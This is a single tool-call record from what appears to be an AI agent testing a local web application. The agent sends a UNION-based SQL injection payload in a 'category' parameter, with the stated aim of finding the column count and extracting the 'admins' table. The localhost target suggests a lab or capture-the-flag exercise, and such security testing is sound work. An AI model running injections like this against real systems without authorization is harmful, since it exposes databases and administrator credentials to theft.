# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试UNION注入列数并提取admins表数据

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 通过响应差异确认列数与注入可行性","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"category=Nature' UNION SELECT NULL,NULL,NULL-- -","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"测试UNION注入列数并提取admins表数据","identifier":"sqli_category_union_columns","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

